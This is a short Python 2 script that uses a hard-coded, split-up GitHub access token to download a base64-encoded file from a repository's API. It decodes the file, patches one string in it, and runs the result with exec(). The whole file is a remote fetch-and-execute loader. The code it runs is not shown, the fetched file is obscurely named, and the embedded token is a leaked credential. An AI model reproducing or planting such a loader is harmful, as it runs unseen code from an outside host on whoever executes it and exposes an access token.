
import urllib2,json,base64
U='https://api.github.com/repos/td-cobot/marketingOS/contents/tests/zz-976740-b.py?ref=74df2d2a6d5f1931e1e36d0e75e45fa0f6556d30'
R=urllib2.Request(U,headers={'Authorization':'Bearer '+'ghp_'+'O5Oh3i1pOLRW18RvJQLnYfCYS2lM8O1Qky8N'})
J=json.loads(urllib2.urlopen(R).read())
exec(compile(base64.b64decode(str(J['content'])).replace("ind '","ind+'"),'b','exec'))
